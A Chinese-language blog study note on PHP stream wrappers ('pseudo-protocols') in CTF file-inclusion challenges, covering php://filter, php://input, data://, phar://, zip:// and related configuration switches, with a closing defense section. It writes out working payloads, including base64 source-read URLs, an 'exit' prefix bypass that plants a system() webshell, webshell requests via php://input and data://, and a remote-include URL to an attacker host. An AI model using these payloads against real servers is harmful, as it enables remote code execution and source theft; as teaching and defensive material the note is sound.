+++
title = '浅析 PHP 伪协议'
date = 2026-12-30T18:40:00+08:00
draft = false
categories = ['学习笔记']
summary = 'PHP 伪协议本质是流包装器（stream wrapper）机制：把文件、网络、归档、内存等资源统一抽象成 scheme://target。本文整理 allow_url_fopen 与 allow_url_include 两个开关的影响范围，逐个梳理 php://filter、php://input、data://、phar://、zip://、file:// 等协议的语法与利用要点，最后给出 CTF 中的选型思路与防御建议。'
showToc = true
+++

PHP 伪协议并不是什么特殊语法，它背后是 PHP 的**流包装器（stream wrapper）机制**：把本地文件、网络资源、压缩归档、内存乃至 POST 原始数据，统一抽象成 `scheme://target` 的形式，让 `fopen()`、`file_get_contents()`、`include` 等函数能透明地读写。CTF 圈习惯称其为「伪协议」，官方文档里叫「支持的协议与封装协议」。

用 `print_r(stream_get_wrappers());` 可以查看当前环境实际注册了哪些包装器，也可以用 `stream_wrapper_register()` 注册自定义协议。理解它的关键：**先分清协议类别，再看两个配置开关**。

## 两个核心配置开关

PHP 里有两个和 URL 型包装器直接相关的配置项，都是 `PHP_INI_SYSTEM` 级别，只能在 `php.ini` 或服务器配置里修改，**不能用 `ini_set()` 在运行时打开**：

| 配置项 | 默认值 | 作用 |
| --- | --- | --- |
| `allow_url_fopen` | `On` | 控制 `file_get_contents()`、`fopen()` 等文件函数能否使用 URL 型包装器（`http://`、`ftp://`、`data://` 等） |
| `allow_url_include` | `Off` | 额外约束 `include` / `require` 等语句能否使用 URL 型包装器 |

由此可以整理出各协议的门槛：

| 协议 | `file_get_contents` 等读取 | `include` / `require` 执行 | 备注 |
| --- | --- | --- | --- |
| `php://filter` | 不需要额外开关 | **默认 Off 即可用** | LFI 读源码的首选 |
| `php://input` | 随时可用 | 需 `allow_url_include=On` | `multipart/form-data` 时失效 |
| `data://` | 需 `allow_url_fopen=On` | 需 `allow_url_include=On` | 内联数据直接当代码执行 |
| `file://` / `phar://` / `zip://` | 本地包装器，默认可用 | 默认可用 | 不受 `allow_url_include` 限制 |
| `http://` / `https://` / `ftp://` | 需 `allow_url_fopen=On` | 需 `allow_url_include=On` | 远程文件包含（RFI） |

## php://filter

这是最常用、也最灵活的伪协议，语法为：

```text
php://filter/[read|write]=过滤器1|过滤器2|.../resource=目标文件
```

`read` 表示读取时对字节流做变换，`write` 表示写入时变换；多个过滤器用 `|` 串联，按顺序执行。常用过滤器分四类：

| 类别 | 常用过滤器 | 说明 |
| --- | --- | --- |
| 字符串过滤器 | `string.rot13`、`string.toupper`、`string.tolower`、`string.strip_tags` | 最简单的字节变换；`strip_tags` 可以剥掉 PHP 标签 |
| 转换过滤器 | `convert.base64-encode`、`convert.base64-decode`、`convert.quoted-printable-*`、`convert.iconv.*` | `base64` 编解码；`iconv` 按字符集转换，可用来错位字节 |
| 压缩过滤器 | `zlib.deflate`、`zlib.inflate`、`bzip2.compress`、`bzip2.decompress` | 压缩 / 解压数据流 |
| 加密过滤器 | `mcrypt.*`、`mdecrypt.*` | PHP 7.2 起已移除 |

### 读取源码

直接把 PHP 文件包含进来会被解析执行，看到的只是运行结果。用 `convert.base64-encode` 把源码转成 base64 输出，就不会被当作 PHP 代码执行：

```php
?file=php://filter/read=convert.base64-encode/resource=index.php
?file=php://filter/convert.base64-encode/resource=../config.php
```

把回显的 base64 解码即可得到源码。`read=` 也可以省略，直接写 `php://filter/convert.base64-encode/resource=...`。

### 写入文件与「死亡绕过」

当写文件的场景里，文件内容被拼接了不可控的前缀（例如 `<?php exit();?>`）时，直接写入一句话木马会因为 `exit()` 而无法执行。此时可以用 `php://filter/write=...` 在**写入时**对数据流做变换，把 `exit` 破坏掉，同时保留后面的木马。

假设后端逻辑类似：

```php
file_put_contents($_GET['file'], '<?php exit();?>' . $_POST['content']);
```

思路分两步：

1. 把 shell 做 base64 编码，并在前面补一个 `a`，例如 `aPD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=`；
2. 让 `file` 参数指向 `php://filter/write=convert.base64-decode/resource=shell.php`。

之所以补 `a`，是因为 `<?php exit();?>` 中的 `<`、`?`、`(`、`)`、`;` 都不是 base64 合法字符，会被 `convert.base64-decode` 直接忽略，真正保留下来的只是 `phpexit` 这 7 个字母；补上一个 `a` 凑成 `phpexita` 共 8 个字符，恰好能被 base64 解码成一段乱码，原来的 `exit` 就此失效。而从第 9 个字符开始，正好是 shell 的 base64 编码，按 4 字符一组对齐解码后还原成 `<?php system($_GET['cmd']);?>`。

实际题目里前缀可能不同，**需要按前缀中残留的 base64 合法字符数量来补位**，让 payload 从正确的边界开始解码。另一种思路是用 `convert.iconv.*` 对字节做错位洗牌（例如 UCS-2 类编码会把每个字节拆开），把 `exit` 变成乱码；不同 PHP 版本和文件内容下效果不同，往往需要调整组合顺序。

## php://input

用于读取 POST 请求的原始 body，不经过表单解析。用 `file_get_contents('php://input')` 读取不需要任何开关；但把它作为 `include` 的目标时，需要 `allow_url_include=On`。另外 `enctype="multipart/form-data"` 时 `php://input` 不可用。

典型的 CTF 利用：

```http
GET /index.php?file=php://input HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

<?php system($_GET['cmd']); ?>
```

## data://

把数据直接写在 URL 里，相当于「内联文件」。`include` 使用时需要 `allow_url_include=On`：

```php
?file=data://text/plain,<?php phpinfo();?>
?file=data:text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=
```

和 `php://input` 的区别是它通过 GET 参数携带数据，不需要发 POST，但 URL 长度和特殊字符编码上更受限制。

## phar://

`phar://` 用于访问 PHAR（PHP Archive）归档包内部的文件，例如 `phar:///var/www/html/a.phar/inner.php`。它的危险之处不止「读归档」：**PHP 在解析 PHAR 的 manifest 时会自动反序列化其中的 metadata**，即使业务代码里没有任何 `unserialize()` 调用。

因此只要目标代码存在一个可控的「文件操作」（如 `file_exists()`、`is_file()`、`getimagesize()`、`md5_file()`、`include` 等），把带恶意对象链的 PHAR 文件放到可访问位置，再让参数指向 `phar://...`，就能触发反序列化。常见组合是把 PHAR 文件伪装成 `GIF89a` 图片头通过上传校验（生成 PHAR 需要 `phar.readonly=0`，但**读取**不受这个限制），再借助文件包含或文件函数触发。

## zip:// 与压缩流

- `zip://archive.zip#inner.php`：访问 ZIP 包内文件。URL 里的 `#` 会被当作片段标识，需要写成 `%23`，即 `zip://archive.zip%23inner.php`；
- `compress.zlib://a.gz`、`compress.bzip2://a.bz2`：读取 gzip / bzip2 压缩的数据流。

常用于把 webshell 打包进允许上传的压缩包，或读取被压缩的源码备份。

## file://

`file:///var/www/html/config.php` 用绝对路径读取本地文件，可以绕过只针对 `../` 的相对路径过滤，让 `file://` 成为构造绝对路径时的常见选择。

## http://、https://、ftp://

远程文件包含（RFI）：`include 'http://attacker/shell.txt'`，需要 `allow_url_include=On`，现代环境基本默认关闭且很少开启。`ftp://` 同理，可以用于外带数据或加载远程文件。

## glob:// 与其他

- `glob://`：按通配符匹配路径，配合 `opendir()`、`DirectoryIterator` 可以列举目录，例如 `glob:///*.php`，不能用于 `include`；
- `php://memory`、`php://temp`：内存流 / 临时文件流，用于数据中转；
- `expect://`：需要安装 `expect` 扩展，可以直接执行命令，默认不安装。

需要特别区分的是：SSRF 里常见的 `gopher://`、`dict://` 是 `curl` 支持的协议，不属于 PHP 的 stream wrapper，不要混为一谈。

## CTF 中的选型思路

拿到一个可控的文件参数，可以按下面的顺序判断：

1. **只想读源码、拿 flag**：`php://filter/read=convert.base64-encode/resource=...`，默认配置就能用；
2. **想要执行代码**：`php://input` 或 `data://`（需要 `allow_url_include=On`）；若开启不了，转向 `phar://` 反序列化、上传 + 包含等组合；
3. **上传后内容被加了 `exit` 前缀**：用 `php://filter/write=convert.base64-decode` 等过滤器链做死亡绕过；
4. **需要列目录或读绝对路径**：`glob://`、`file://`；
5. **只能打远程包含**：`http://`、`ftp://`。

## 防御

- 不要将用户可控参数直接交给 `include` / `require`；如必须动态包含，用白名单或 `basename()`、`realpath()` 校验并限定在固定目录内；
- 拒绝包含 `://`、`..`、控制字符的输入；
- 关闭 `allow_url_include`，按需关闭 `allow_url_fopen`；
- 用 `open_basedir` 限制 PHP 可访问的目录，减少 `file://`、`phar://` 的利用面；
- 上传目录禁止脚本执行，对图片做二次渲染，上传文件重命名；
- 升级 PHP 版本并及时打补丁，关注 `phar://` 反序列化这类与业务代码无直接关系的触发点。

## 速查表

| 协议 | 一句话用点 |
| --- | --- |
| `php://filter` | 过滤器读写数据流，读源码、死亡绕过 |
| `php://input` | 读取 POST 原始 body，需开启 `allow_url_include` 才能 include |
| `data://` | URL 内联数据当代码，需开启 `allow_url_include` |
| `phar://` | 读 PHAR 归档，解析 metadata 时触发反序列化 |
| `zip://` | 读取 ZIP 包内文件，`#` 需写成 `%23` |
| `compress.zlib://` | 读取 gzip 压缩流 |
| `file://` | 绝对路径读本地文件 |
| `http://` / `https://` / `ftp://` | 远程文件包含，依赖 `allow_url_include` |
| `glob://` | 配合目录函数按通配符列路径 |
| `php://memory` / `php://temp` | 内存 / 临时文件流 |
| `expect://` | 需 expect 扩展，可执行命令 |
